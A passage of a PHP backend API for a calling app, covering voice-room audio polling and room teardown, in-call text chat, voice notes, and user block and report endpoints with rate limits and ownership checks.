        $mc = $pdo->prepare('SELECT 1 FROM tag_room_members WHERE room_code = ? AND device_id = ? LIMIT 1');
        $mc->execute([$code, $deviceId]);
        if (!$mc->fetchColumn()) json_response(['ok' => true, 'burned' => true, 'chunks' => []]);
        $st = $pdo->prepare('SELECT sender_tag, seq, sample_rate, codec, audio_b64 FROM tag_room_audio WHERE room_code = ? AND sender_device_id <> ? AND created_at >= ? ORDER BY seq DESC LIMIT 16');
        $st->execute([$code, $deviceId, $now - 6]);
        $chunks = [];
        foreach ($st->fetchAll() as $r) {
            $stag = (string)$r['sender_tag'];
            $seqVal = (int)$r['seq'];
            $lastSeen = (int)($sinceMap[$stag] ?? 0);
            if ($seqVal > $lastSeen) {
                $chunks[] = [
                    'sender_tag' => $stag,
                    'seq' => $seqVal,
                    'sample_rate' => (int)$r['sample_rate'],
                    'codec' => (string)$r['codec'],
                    'audio_b64' => (string)$r['audio_b64'],
                ];
            }
        }
        usort($chunks, static function (array $a, array $b): int {
            return $a['seq'] <=> $b['seq'];
        });
        json_response(['ok' => true, 'burned' => false, 'chunks' => $chunks]);
    }

    if ($action === 'room_leave' || $action === 'room_burn') {
        $code = strtoupper((string)preg_replace('/[^A-Z0-9]/i', '', (string)($input['room_code'] ?? '')));
        $rs = $pdo->prepare('SELECT host_device_id, is_burnable FROM tag_rooms WHERE room_code = ? LIMIT 1');
        $rs->execute([$code]);
        $room = $rs->fetch();
        if (!$room) json_response(['ok' => true, 'burned' => true]);

        $mc = $pdo->prepare('SELECT 1 FROM tag_room_members WHERE room_code = ? AND device_id = ? LIMIT 1');
        $mc->execute([$code, $deviceId]);
        $isMember = (bool)$mc->fetchColumn();
        $isHost = (string)$room['host_device_id'] === $deviceId;

        if ($action === 'room_burn') {
            if (!$isHost && !($isMember && (int)$room['is_burnable'] === 1)) {
                json_response(['ok' => false, 'error' => 'Only the host can destroy this room'], 403);
            }
            $wipeRoomCompletely($pdo, $code);
            json_response(['ok' => true, 'burned' => true]);
        }

        $pdo->prepare('DELETE FROM tag_room_members WHERE room_code = ? AND device_id = ?')->execute([$code, $deviceId]);
        $pdo->prepare('DELETE FROM tag_room_audio WHERE room_code = ? AND sender_device_id = ?')->execute([$code, $deviceId]);
        $rem = $pdo->prepare('SELECT COUNT(*) FROM tag_room_members WHERE room_code = ?');
        $rem->execute([$code]);
        $remaining = (int)$rem->fetchColumn();
        $burned = false;
        if ((int)$room['is_burnable'] === 1 && ($remaining === 0 || $isHost)) {
            $wipeRoomCompletely($pdo, $code);
            $burned = true;
        }
        json_response(['ok' => true, 'burned' => $burned, 'remaining' => $remaining]);
    }

    // 4) IN-CALL LIVE TEXT CHAT (works for both SIP & @tag calls)
    if ($action === 'incall_chat_send') {
        $key = (string)preg_replace('/[^a-zA-Z0-9._:@-]/', '', substr(trim((string)($input['channel_key'] ?? '')), 0, 80));
        $body = substr(trim((string)($input['body'] ?? '')), 0, 500);
        $label = substr(trim((string)($input['sender_label'] ?? '')), 0, 40);
        if ($key === '' || $body === '') json_response(['ok' => false, 'error' => 'Empty message'], 400);
        if ($label === '') {
            $me = $getMyProfile($pdo, $deviceId);
            $label = $me ? ('@' . (string)$me['tag_handle']) : ((string)($devRow['sip_username'] ?? 'Caller'));
        }
        $pdo->prepare('INSERT INTO incall_chat_messages (channel_key, sender_device_id, sender_label, body, created_at) VALUES (?, ?, ?, ?, ?)')
            ->execute([$key, $deviceId, $label, $body, $now]);
        json_response(['ok' => true, 'id' => (int)$pdo->lastInsertId(), 'sender_label' => $label, 'created_at' => $now]);
    }

    if ($action === 'incall_chat_poll') {
        $key = (string)preg_replace('/[^a-zA-Z0-9._:@-]/', '', substr(trim((string)($input['channel_key'] ?? '')), 0, 80));
        $sinceId = max(0, (int)($input['since_id'] ?? 0));
        if ($key === '') json_response(['ok' => true, 'messages' => []]);
        $st = $pdo->prepare('SELECT id, sender_device_id, sender_label, body, created_at FROM incall_chat_messages WHERE channel_key = ? AND id > ? ORDER BY id ASC LIMIT 50');
        $st->execute([$key, $sinceId]);
        $msgs = [];
        foreach ($st->fetchAll() as $r) {
            $msgs[] = [
                'id' => (int)$r['id'],
                'sender_label' => (string)$r['sender_label'],
                'is_me' => (string)$r['sender_device_id'] === $deviceId,
                'body' => (string)$r['body'],
                'created_at' => (int)$r['created_at'],
            ];
        }
        json_response(['ok' => true, 'messages' => $msgs]);
    }

    // 5) VOICE NOTES (unanswered call drop / P2P / @tag inbox)
    if ($action === 'voice_note_send') {
        $me = $getMyProfile($pdo, $deviceId);
        $senderTag = $me ? (string)$me['tag_handle'] : $cleanTag((string)($input['sender_tag'] ?? $devRow['sip_username'] ?? ''));
        $senderDisp = $me ? (string)$me['display_name'] : substr(trim((string)($input['sender_display'] ?? $senderTag)), 0, 50);
        if ($senderTag === '') $senderTag = 'user_' . substr(md5($deviceId), 0, 6);

        $rcptRaw = trim((string)($input['recipient_tag'] ?? ''));
        $rcptClean = $cleanTag($rcptRaw);
        $durSec = max(1, min(180, (int)($input['duration_sec'] ?? 1)));
        $mime = in_array((string)($input['mime_type'] ?? 'audio/mp4'), ['audio/mp4', 'audio/3gpp', 'audio/amr', 'audio/m4a'], true)
            ? (string)$input['mime_type'] : 'audio/mp4';
        $codec = in_array((string)($input['codec'] ?? 'aac'), ['aac', 'amr_nb'], true) ? (string)$input['codec'] : 'aac';
        $contextNote = substr(trim((string)($input['context_note'] ?? '')), 0, 120);
        $b64 = trim((string)($input['audio_b64'] ?? ''));

        if ($rcptClean === '' || $b64 === '' || strlen($b64) > 850000 || !preg_match('/^[A-Za-z0-9+\/=]+$/', $b64)) {
            json_response(['ok' => false, 'error' => 'Invalid or oversized voice note (max ~600 KB)'], 400);
        }

        // Resolve target device if @tag or SIP account matches
        $rcptDev = '';
        $tp = $pdo->prepare('SELECT device_id, tag_handle FROM tag_profiles WHERE lower(tag_handle) = lower(?) LIMIT 1');
        $tp->execute([$rcptClean]);
        $tRow = $tp->fetch();
        if ($tRow) {
            $rcptDev = (string)$tRow['device_id'];
            $rcptClean = (string)$tRow['tag_handle'];
        } else {
            $ds = $pdo->prepare('SELECT device_id FROM devices WHERE lower(trim(sip_username)) = lower(?) AND is_blocked = 0 LIMIT 1');
            $ds->execute([ltrim($rcptRaw, '@')]);
            $dRow = $ds->fetch();
            if ($dRow) $rcptDev = (string)$dRow['device_id'];
        }

        if ($rcptDev !== '' && $isBlockedBetween($pdo, $rcptDev, $deviceId, $senderTag)) {
            json_response(['ok' => false, 'code' => 'blocked', 'error' => 'Cannot send voice note to this user.'], 200);
        }

        // Rate limit: 30 voice notes per hour
        $rl = $pdo->prepare('SELECT COUNT(*) FROM tag_voice_notes WHERE sender_device_id = ? AND created_at >= ?');
        $rl->execute([$deviceId, $now - 3600]);
        if ((int)$rl->fetchColumn() >= 30) {
            json_response(['ok' => false, 'error' => 'Voice note hourly limit reached.'], 429);
        }

        $noteId = bin2hex(random_bytes(12));
        $rawSize = (int)(strlen($b64) * 0.75);
        $pdo->prepare('
            INSERT INTO tag_voice_notes
                (note_id, sender_device_id, sender_tag, sender_display, recipient_tag, recipient_device_id, duration_sec, mime_type, codec, size_bytes, audio_b64, context_note, is_read, created_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, 0, ?)
        ')->execute([
            $noteId, $deviceId, $senderTag, $senderDisp !== '' ? $senderDisp : ('@' . $senderTag),
            $rcptClean, $rcptDev, $durSec, $mime, $codec, $rawSize, $b64, $contextNote, $now,
        ]);

        json_response(['ok' => true, 'note_id' => $noteId, 'created_at' => $now, 'size_bytes' => $rawSize]);
    }

    if ($action === 'voice_note_list') {
        $me = $getMyProfile($pdo, $deviceId);
        $myTag = $me ? (string)$me['tag_handle'] : $cleanTag((string)($devRow['sip_username'] ?? ''));
        $st = $pdo->prepare("
            SELECT note_id, sender_device_id, sender_tag, sender_display, recipient_tag, duration_sec, mime_type, codec, size_bytes, context_note, is_read, created_at
            FROM tag_voice_notes
            WHERE sender_device_id = ? OR recipient_device_id = ? OR (? <> '' AND lower(recipient_tag) = lower(?))
            ORDER BY created_at DESC LIMIT 40
        ");
        $st->execute([$deviceId, $deviceId, $myTag, $myTag]);
        $list = [];
        foreach ($st->fetchAll() as $r) {
            $list[] = [
                'note_id' => (string)$r['note_id'],
                'is_outgoing' => (string)$r['sender_device_id'] === $deviceId,
                'sender_tag' => (string)$r['sender_tag'],
                'sender_display' => (string)$r['sender_display'],
                'recipient_tag' => (string)$r['recipient_tag'],
                'duration_sec' => (int)$r['duration_sec'],
                'mime_type' => (string)$r['mime_type'],
                'codec' => (string)$r['codec'],
                'size_bytes' => (int)$r['size_bytes'],
                'context_note' => (string)$r['context_note'],
                'is_read' => (int)$r['is_read'] === 1,
                'created_at' => (int)$r['created_at'],
            ];
        }
        json_response(['ok' => true, 'notes' => $list]);
    }

    if ($action === 'voice_note_get') {
        $nid = preg_replace('/[^a-f0-9]/i', '', (string)($input['note_id'] ?? ''));
        if ($nid === '') json_response(['ok' => false, 'error' => 'note_id required'], 400);
        $me = $getMyProfile($pdo, $deviceId);
        $myTag = $me ? (string)$me['tag_handle'] : $cleanTag((string)($devRow['sip_username'] ?? ''));
        $st = $pdo->prepare('SELECT * FROM tag_voice_notes WHERE note_id = ? LIMIT 1');
        $st->execute([$nid]);
        $r = $st->fetch();
        if (!$r) json_response(['ok' => false, 'error' => 'Voice note not found'], 404);
        $isOwner = ((string)$r['sender_device_id'] === $deviceId)
            || ((string)$r['recipient_device_id'] === $deviceId)
            || ($myTag !== '' && strtolower((string)$r['recipient_tag']) === strtolower($myTag));
        if (!$isOwner) json_response(['ok' => false, 'error' => 'Forbidden'], 403);
        if ((string)$r['sender_device_id'] !== $deviceId && (int)$r['is_read'] === 0) {
            $pdo->prepare('UPDATE tag_voice_notes SET is_read = 1 WHERE note_id = ?')->execute([$nid]);
        }
        json_response([
            'ok' => true,
            'note_id' => $nid,
            'mime_type' => (string)$r['mime_type'],
            'codec' => (string)$r['codec'],
            'duration_sec' => (int)$r['duration_sec'],
            'audio_b64' => (string)$r['audio_b64'],
        ]);
    }

    if ($action === 'voice_note_delete') {
        $nid = preg_replace('/[^a-f0-9]/i', '', (string)($input['note_id'] ?? ''));
        $me = $getMyProfile($pdo, $deviceId);
        $myTag = $me ? (string)$me['tag_handle'] : $cleanTag((string)($devRow['sip_username'] ?? ''));
        $pdo->prepare("DELETE FROM tag_voice_notes WHERE note_id = ? AND (sender_device_id = ? OR recipient_device_id = ? OR (? <> '' AND lower(recipient_tag) = lower(?)))")
            ->execute([$nid, $deviceId, $deviceId, $myTag, $myTag]);
        json_response(['ok' => true]);
    }

    // 6) BLOCK & REPORT PROTECTION
    if ($action === 'tag_block_set') {
        $targetTag = $cleanTag((string)($input['target_tag'] ?? ''));
        $shouldBlock = !empty($input['blocked']);
        if ($targetTag === '') json_response(['ok' => false, 'error' => 'Invalid @tag'], 400);
        if ($shouldBlock) {
            $tp = $pdo->prepare('SELECT device_id FROM tag_profiles WHERE lower(tag_handle) = lower(?) LIMIT 1');
            $tp->execute([$targetTag]);
            $tDev = (string)($tp->fetchColumn() ?: '');
            $pdo->prepare('INSERT OR REPLACE INTO tag_blocks (blocker_device_id, blocked_tag, blocked_device_id, created_at) VALUES (?, ?, ?, ?)')
                ->execute([$deviceId, $targetTag, $tDev, $now]);
        } else {
            $pdo->prepare('DELETE FROM tag_blocks WHERE blocker_device_id = ? AND lower(blocked_tag) = lower(?)')
                ->execute([$deviceId, $targetTag]);
        }
        json_response(['ok' => true, 'target_tag' => $targetTag, 'blocked' => $shouldBlock]);
    }

    if ($action === 'tag_block_list') {
        $st = $pdo->prepare('SELECT blocked_tag, created_at FROM tag_blocks WHERE blocker_device_id = ? ORDER BY created_at DESC');
        $st->execute([$deviceId]);
        $out = [];
        foreach ($st->fetchAll() as $r) {
            $out[] = ['tag_handle' => (string)$r['blocked_tag'], 'created_at' => (int)$r['created_at']];
        }
        json_response(['ok' => true, 'blocked' => $out]);
    }

    if ($action === 'tag_report_user') {
        $targetTag = $cleanTag((string)($input['target_tag'] ?? ''));
        $reason = substr(trim((string)($input['reason'] ?? 'Other')), 0, 60);
        $details = substr(trim((string)($input['details'] ?? '')), 0, 400);
        $alsoBlock = !empty($input['also_block']);
        if ($targetTag === '' || $reason === '') json_response(['ok' => false, 'error' => 'Target @tag and reason are required'], 400);
        $rl = $pdo->prepare('SELECT COUNT(*) FROM tag_reports WHERE reporter_device_id = ? AND created_at >= ?');
        $rl->execute([$deviceId, $now - 3600]);
        if ((int)$rl->fetchColumn() >= 15) {
            json_response(['ok' => false, 'error' => 'Too many reports submitted recently.'], 429);
        }
        $me = $getMyProfile($pdo, $deviceId);
        $tp = $pdo->prepare('SELECT device_id FROM tag_profiles WHERE lower(tag_handle) = lower(?) LIMIT 1');
        $tp->execute([$targetTag]);
        $tDev = (string)($tp->fetchColumn() ?: '');
        $pdo->prepare('INSERT INTO tag_reports (reporter_device_id, reporter_tag, target_tag, target_device_id, reason, details, created_at) VALUES (?, ?, ?, ?, ?, ?, ?)')
            ->execute([$deviceId, $me ? (string)$me['tag_handle'] : '', $targetTag, $tDev, $reason, $details, $now]);
        if ($alsoBlock) {
            $pdo->prepare('INSERT OR REPLACE INTO tag_blocks (blocker_device_id, blocked_tag, blocked_device_id, created_at) VALUES (?, ?, ?, ?)')
                ->execute([$deviceId, $targetTag, $tDev, $now]);
        }
        json_response(['ok' => true, 'reported' => true, 'blocked' => $alsoBlock]);
    }
    } catch (Throwable $tagEx) {
        error_log('[SalamCaller tag API] ' . $tagEx->getMessage());
        json_response(['ok' => false, 'error' => 'Server error while processing @tag request. Please retry.'], 500);
    }
}

json_response(['ok' => false, 'error' => 'Unknown action'], 400);

